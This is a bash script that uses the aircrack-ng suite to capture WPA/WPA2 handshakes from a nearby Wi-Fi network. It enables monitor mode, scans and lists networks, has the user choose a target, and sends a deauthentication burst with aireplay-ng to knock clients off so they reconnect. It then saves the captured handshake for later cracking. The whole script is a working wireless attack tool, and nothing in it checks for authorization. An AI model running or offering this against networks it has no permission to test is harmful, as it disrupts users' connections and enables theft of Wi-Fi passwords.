#!/bin/bash
# Simple "Export Handshake" helper using aircrack-ng suite
# Captures WPA/WPA2 handshake for a chosen network and saves a .cap file.

set -e

# Colors
Red="\e[1;91m"
Green="\e[0;92m"
Yellow="\e[0;93m"
White="\e[0;97m"

# Defaults
HANDSHAKE_WAIT_MINUTES=2   # How long to capture before stopping
SCAN_SECONDS=15            # How long to scan for networks

# Print helpers
info() { echo -e "[${Green}Info${White}] $*"; }
warn() { echo -e "[${Yellow}Warn${White}] $*"; }
err()  { echo -e "[${Red}Error${White}] $*" 1>&2; }

require_root() {
  if [ "$(id -u)" -ne 0 ]; then
    err "Please run as root (use sudo)."
    exit 1
  fi
}

require_tools() {
  local missing=()
  for cmd in airmon-ng airodump-ng aireplay-ng; do
    if ! command -v "$cmd" >/dev/null 2>&1; then
      missing+=("$cmd")
    fi
  done
  if (( ${#missing[@]} > 0 )); then
    err "Missing tools: ${missing[*]}"
    echo -e "${White}Install 'aircrack-ng' package, e.g.:${Yellow} sudo apt-get install -y aircrack-ng${White}"
    exit 1
  fi
}

pick_interface() {
  # Try auto-detect first wireless interface
  local auto
  auto=$(iw dev 2>/dev/null | awk '$1=="Interface"{print $2; exit}')
  read -r -p "Wireless interface [default: ${auto:-wlan0}]: " IFACE
  IFACE=${IFACE:-${auto:-wlan0}}
  if ! ip link show "$IFACE" >/dev/null 2>&1; then
    err "Interface '$IFACE' not found. Available interfaces:"
    ip -o link show | awk -F': ' '{print " - "$2}'
    exit 1
  fi
}

start_monitor() {
  info "Enabling monitor mode on $IFACE..."
  airmon-ng start "$IFACE" >/dev/null
  MON_IFACE="${IFACE}mon"
  # Best effort check
  if ! ip link show "$MON_IFACE" >/dev/null 2>&1; then
    # Fallback: find any monitor interface
    MON_IFACE=$(iw dev 2>/dev/null | awk '/Interface/ {iface=$2} /type/ && $2=="monitor" {print iface; exit}')
  fi
  if [ -z "$MON_IFACE" ] || ! ip link show "$MON_IFACE" >/dev/null 2>&1; then
    err "Failed to create/find monitor interface."
    exit 1
  fi
  info "Monitor interface: $MON_IFACE"
}

cleanup() {
  # Stop any lingering airodump processes started by this script
  if [ -n "${DUMP_PID:-}" ] && ps -p "$DUMP_PID" >/dev/null 2>&1; then
    kill "$DUMP_PID" 2>/dev/null || true
  fi
  # Stop monitor mode
  if [ -n "${MON_IFACE:-}" ] && ip link show "$MON_IFACE" >/dev/null 2>&1; then
    airmon-ng stop "$MON_IFACE" >/dev/null || true
  fi
}
trap cleanup EXIT

scan_networks() {
  info "Scanning for nearby Wi-Fi networks (${SCAN_SECONDS}s)..."
  local prefix="scan"
  airodump-ng --output-format csv --write "$prefix" "$MON_IFACE" >/dev/null &
  local pid=$!
  sleep "$SCAN_SECONDS"
  kill "$pid" 2>/dev/null || true

  local csv="${prefix}-01.csv"
  if [ ! -f "$csv" ]; then
    err "Scan CSV not generated."
    exit 1
  fi

  # Extract AP lines up to the 'Station' section; keep non-empty ESSID
  # Also record mapping from displayed index -> actual CSV line number
  awk -F',' 'BEGIN{i=0} /^Station/{exit} NR>2 {
    # trim
    for(j=1;j<=NF;j++){gsub(/^ +| +$/, "", $j)}
    if($1!="" && $4!="" && $14!="") {
      i++; printf "%3d) %-30s ch:%-3s bssid:%s\n", i, $14, $4, $1
      printf "#MAP# %d %d\n", i, NR >> "scan.map"
    }
  }' "$csv" > scan.list

  if ! [ -s scan.list ]; then
    err "No networks found. Try increasing scan duration or moving closer."
    exit 1
  fi

  echo -e "\n${Red}Select a target network by number:${White}"
  cat scan.list

  local choice
  while true; do
    read -r -p "Number: " choice
    [[ "$choice" =~ ^[0-9]+$ ]] || { warn "Enter a valid number."; continue; }
    if awk 'BEGIN{ok=0} $1=="#MAP#" && $2=='"$choice"' {ok=1; exit} END{exit !ok}' scan.map; then
      local lineNo
      lineNo=$(awk '$1=="#MAP#" && $2=='"$choice"' {print $3; exit}' scan.map)
      # Extract values from the chosen CSV line (robust against special chars)
      BSSID=$(awk -F',' 'NR=='"$lineNo"' {gsub(/^ +| +$/, "", $1); print $1}' "$csv")
      CH=$(awk -F',' 'NR=='"$lineNo"' {gsub(/^ +| +$/, "", $4); print $4}' "$csv")
      ESSID=$(awk -F',' 'NR=='"$lineNo"' {gsub(/^ +| +$/, "", $14); print $14}' "$csv")
      break
    else
      warn "Out of range."
    fi
  done

  # Sanitize ESSID for filenames
  SAFE_ESSID=${ESSID// /_}
  SAFE_ESSID=${SAFE_ESSID//[^A-Za-z0-9_\-\.]/}
  # Sanitize BSSID for filenames (replace colons with dashes)
  SAFE_BSSID=${BSSID//:/-}
  rm -f scan.list scan.map "$csv" 2>/dev/null || true
}

capture_handshake() {
  local out_prefix="handshake_${SAFE_ESSID:-target}_${SAFE_BSSID:-bssid}"
  info "Starting targeted capture on $BSSID (ch:$CH)..."
  airodump-ng --bssid "$BSSID" --channel "$CH" --output-format pcap --write "$out_prefix" "$MON_IFACE" >/dev/null &
  DUMP_PID=$!

  info "Sending short deauth burst to prompt handshake (if clients present)..."
  if ! aireplay-ng --deauth 20 -a "$BSSID" "$MON_IFACE" >/dev/null 2>&1; then
    warn "Deauth failed or not permitted; continuing passive capture."
  fi

  info "Capturing for ${HANDSHAKE_WAIT_MINUTES} minute(s)..."
  sleep $((HANDSHAKE_WAIT_MINUTES * 60))

  # Stop capture
  if ps -p "$DUMP_PID" >/dev/null 2>&1; then
    kill "$DUMP_PID" 2>/dev/null || true
  fi

  local cap_file="${out_prefix}-01.cap"
  if [ -f "$cap_file" ]; then
    # Write simple metadata alongside capture
    {
      echo "ESSID: $ESSID"
      echo "BSSID: $BSSID"
      echo "Channel: $CH"
      echo "Interface: $IFACE (mon: $MON_IFACE)"
      echo "Timestamp: $(date -Is)"
    } > "${out_prefix}.info"
    echo -e "[${Green}Saved${White}] $cap_file"
    echo -e "[${Yellow}Note${White}] Use your preferred tool later to verify/extract the handshake."
  else
    err "Capture file not found. Try again, ensure clients are connected, or increase wait time."
    exit 1
  fi
}

main() {
  echo -e "\n${Yellow}=== Export Handshake (aircrack-ng) ===${White}\n"
  require_root
  require_tools
  pick_interface
  start_monitor
  scan_networks
  echo -e "\n[${Green}Target${White}] ESSID: ${ESSID} | BSSID: ${BSSID} | CH: ${CH}"
  capture_handshake
}

main "$@"
